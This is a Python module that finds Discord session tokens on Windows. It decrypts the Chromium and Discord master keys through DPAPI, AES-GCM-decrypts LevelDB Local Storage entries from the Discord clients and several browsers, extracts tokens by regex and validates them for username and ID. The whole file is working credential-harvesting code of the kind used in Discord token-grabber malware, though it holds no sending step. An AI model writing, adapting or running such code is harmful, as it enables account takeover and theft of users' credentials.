from __future__ import annotations

import asyncio
import base64
import ctypes
import json
import os
import re
from ctypes import wintypes
from dataclasses import dataclass
from pathlib import Path
from typing import Awaitable, Callable

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

IS_WINDOWS = os.name == "nt"

# ── Markers ──────────────────────────────────────────────────
DISCORD_CLIENT_MARKER = b"dQw4w9WgXcQ:"
LEVELDB_SKIP = {"LOCK", "LOG", "LOG.old", "CURRENT"}
LEVELDB_SKIP_PREFIX = "MANIFEST-"

# ── Paths ────────────────────────────────────────────────────
_APPDATA = os.environ.get("APPDATA", "")
_LOCALAPPDATA = os.environ.get("LOCALAPPDATA", "")

DISCORD_CLIENTS: dict[str, str] = {
    "Discord Stable":      os.path.join(_APPDATA, "discord"),
    "Discord PTB":         os.path.join(_APPDATA, "discordptb"),
    "Discord Canary":      os.path.join(_APPDATA, "discordcanary"),
    "Discord Development": os.path.join(_APPDATA, "discorddevelopment"),
}

BROWSER_PATHS: dict[str, tuple[str, str]] = {
    "Chrome":       (os.path.join(_LOCALAPPDATA, "Google", "Chrome", "User Data"), "multi"),
    "Chrome Beta":  (os.path.join(_LOCALAPPDATA, "Google", "Chrome Beta", "User Data"), "multi"),
    "Edge":         (os.path.join(_LOCALAPPDATA, "Microsoft", "Edge", "User Data"), "multi"),
    "Brave":        (os.path.join(_LOCALAPPDATA, "BraveSoftware", "Brave-Browser", "User Data"), "multi"),
    "Vivaldi":      (os.path.join(_LOCALAPPDATA, "Vivaldi", "User Data"), "multi"),
    "Opera":        (os.path.join(_APPDATA, "Opera Software", "Opera Stable"), "single"),
    "Opera GX":     (os.path.join(_APPDATA, "Opera Software", "Opera GX Stable"), "single"),
}

# ── Token regex (post-decryption / plaintext) ────────────────
# Regular: <user_id_b64>.<timestamp_b64>.<hmac_b64>  |  MFA: mfa.<long>
_TOKEN_RE = re.compile(
    r"(?<![A-Za-z0-9_-])"
    r"([A-Za-z0-9_-]{20,32}\.[A-Za-z0-9_-]{5,12}\.[A-Za-z0-9_-]{25,60}"
    r"|mfa\.[A-Za-z0-9_-]{70,140})"
    r"(?![A-Za-z0-9_-])"
)

ProgressCb = Callable[[str, int, int, str], None]

_TOKEN_RE_BYTES = re.compile(
    rb"(?<![A-Za-z0-9_-])"
    rb"([A-Za-z0-9_-]{20,32}\.[A-Za-z0-9_-]{5,12}\.[A-Za-z0-9_-]{25,60}"
    rb"|mfa\.[A-Za-z0-9_-]{70,140})"
    rb"(?![A-Za-z0-9_-])"
)

def is_discord_token(s: str) -> bool:
    if not s:
        return False
    return bool(_TOKEN_RE.fullmatch(s.strip()))


@dataclass
class FoundToken:
    token: str
    source: str
    kind: str = "unknown"       # "discord_client" | "browser"
    valid: bool = False
    username: str = ""
    user_id: int = 0
    avatar: str = ""
    error: str = ""


class _DATA_BLOB(ctypes.Structure):
    _fields_ = [
        ("cbData", wintypes.DWORD),
        ("pbData", ctypes.POINTER(ctypes.c_char)),
    ]


def _dpapi_decrypt(encrypted: bytes) -> bytes | None:
    if not IS_WINDOWS:
        return None
    try:
        crypt32 = ctypes.windll.crypt32
        kernel32 = ctypes.windll.kernel32
        blob_in = _DATA_BLOB(
            len(encrypted),
            ctypes.cast(ctypes.create_string_buffer(encrypted),
                        ctypes.POINTER(ctypes.c_char)),
        )
        blob_out = _DATA_BLOB()
        if not crypt32.CryptUnprotectData(
            ctypes.byref(blob_in), None, None, None, None, 0,
            ctypes.byref(blob_out),
        ):
            return None
        result = ctypes.string_at(blob_out.pbData, blob_out.cbData)
        kernel32.LocalFree(blob_out.pbData)
        return result
    except Exception:
        return None


def _read_master_key(app_dir: Path) -> bytes | None:
    local_state = app_dir / "Local State"
    if not local_state.is_file():
        return None
    try:
        state = json.loads(local_state.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return None
    enc_b64 = ((state.get("os_crypt") or {}).get("encrypted_key") or "").strip()
    if not enc_b64:
        return None
    try:
        raw = base64.b64decode(enc_b64)
    except Exception:
        return None
    if raw[:5] != b"DPAPI":
        return None
    return _dpapi_decrypt(raw[5:])


# ── AES-GCM ─────────────────────────────────────────────────
def _aes_decrypt(key: bytes, nonce: bytes, ct: bytes) -> str | None:
    try:
        return AESGCM(key).decrypt(nonce, ct, None).decode("utf-8", errors="ignore")
    except Exception:
        return None


def _decrypt_v10(key: bytes, blob: bytes) -> str | None:
    """blob = b'v10'|b'v11' + nonce(12) + ciphertext+tag."""
    if len(blob) < 15 or blob[:3] not in (b"v10", b"v11"):
        return None
    return _aes_decrypt(key, blob[3:15], blob[15:])


def _decrypt_discord_client_b64(key: bytes, b64: str) -> str | None:
    try:
        blob = base64.b64decode(b64, validate=False)
    except Exception:
        return None
    if len(blob) < 15:
        return None
    return _aes_decrypt(key, blob[3:15], blob[15:])


# ── LevelDB scanning ────────────────────────────────────────
def _iter_files(leveldb: Path):
    try:
        for f in leveldb.iterdir():
            if not f.is_file():
                continue
            if f.name in LEVELDB_SKIP or f.name.startswith(LEVELDB_SKIP_PREFIX):
                continue
            yield f
    except OSError:
        return


def _scan_discord_client(leveldb: Path, key: bytes) -> list[str]:
    out: list[str] = []
    for f in _iter_files(leveldb):
        try:
            data = f.read_bytes()
        except OSError:
            continue
        for m in re.finditer(rb"dQw4w9WgXcQ:([A-Za-z0-9+/=]+)", data):
            plain = _decrypt_discord_client_b64(key, m.group(1).decode("ascii", "ignore"))
            if plain and is_discord_token(plain):
                out.append(plain.strip())
    return out


def _scan_browser(leveldb: Path, key: bytes | None) -> list[str]:
    out: list[str] = []
    for f in _iter_files(leveldb):
        try:
            data = f.read_bytes()
        except OSError:
            continue
        for m in _TOKEN_RE_BYTES.finditer(data):
            try:
                tok = m.group(1).decode("ascii").strip()
            except UnicodeDecodeError:
                continue
            if is_discord_token(tok):
                out.append(tok)
        if key:
            for m in re.finditer(rb"v1[01][A-Za-z0-9+/=]{20,2000}", data):
                plain = _decrypt_v10(key, m.group(0))
                if plain and is_discord_token(plain):
                    out.append(plain.strip())
    return out

# ── Public API ──────────────────────────────────────────────
def _emit(cb: ProgressCb | None, stage: str, cur: int, total: int, detail: str = "") -> None:
    if cb:
        try:
            cb(stage, cur, total, detail)
        except Exception:
            pass


def _profiles(base: str, mode: str) -> list[tuple[str, Path]]:
    p = Path(base)
    if not p.is_dir():
        return []
    if mode == "single":
        lv = p / "Local Storage" / "leveldb"
        return [("Default", lv)] if lv.is_dir() else []
    out: list[tuple[str, Path]] = []
    try:
        for child in p.iterdir():
            if not child.is_dir():
                continue
            if child.name != "Default" and not child.name.startswith("Profile "):
                continue
            lv = child / "Local Storage" / "leveldb"
            if lv.is_dir():
                out.append((child.name, lv))
    except OSError:
        pass
    return out


def extract_all(progress_cb: ProgressCb | None = None) -> list[FoundToken]:
    if not IS_WINDOWS:
        return []
    results: list[FoundToken] = []
    seen: dict[str, FoundToken] = {}

    for name, path in DISCORD_CLIENTS.items():
        try:
            app_dir = Path(path)
            leveldb = app_dir / "Local Storage" / "leveldb"
            if not leveldb.is_dir():
                continue
            _emit(progress_cb, "extract", 0, 0, name)
            key = _read_master_key(app_dir)
            if not key:
                continue
            for tok in _scan_discord_client(leveldb, key):
                if tok in seen:
                    continue
                ft = FoundToken(token=tok, source=name, kind="discord_client")
                seen[tok] = ft
                results.append(ft)
        except Exception:
            continue

    for name, (base, mode) in BROWSER_PATHS.items():
        try:
            profiles = _profiles(base, mode)
            if not profiles:
                continue
            key = _read_master_key(Path(base))
            for pname, leveldb in profiles:
                try:
                    _emit(progress_cb, "extract", 0, 0, f"{name} ({pname})")
                    for tok in _scan_browser(leveldb, key):
                        if tok in seen:
                            continue
                        ft = FoundToken(
                            token=tok,
                            source=f"{name} ({pname})",
                            kind="browser",
                        )
                        seen[tok] = ft
                        results.append(ft)
                except Exception:
                    continue
        except Exception:
            continue

    _emit(progress_cb, "extract", len(results), len(results))
    return results

async def validate_all(
    tokens: list[FoundToken],
    verify_fn: Callable[[str], Awaitable[tuple[int | None, dict | None, str | None]]],
    progress_cb: ProgressCb | None = None,
    max_concurrent: int = 2,
    should_stop: Callable[[], bool] | None = None,
) -> None:
    if not tokens:
        return
    sem = asyncio.Semaphore(max_concurrent)
    total = len(tokens)
    done = 0

    async def _one(ft: FoundToken) -> None:
        nonlocal done
        if should_stop and should_stop():
            return
        async with sem:
            if should_stop and should_stop():
                return
            try:
                status, data, _err = await verify_fn(ft.token)
            except Exception:
                status, data = None, None
            if status == 200 and data and "id" in data:
                ft.valid = True
                ft.username = str(data.get("username", ""))
                try:
                    ft.user_id = int(data["id"])
                except (TypeError, ValueError):
                    ft.user_id = 0
                ft.avatar = str(data.get("avatar") or "")
            elif status == 401:
                ft.error = "invalid"
            elif status == 429:
                ft.error = "rate_limited"
            elif status is None:
                ft.error = "network"
            elif status is not None:
                ft.error = f"http_{status}"
            done += 1
            _emit(progress_cb, "validate", done, total)

    await asyncio.gather(*[_one(t) for t in tokens])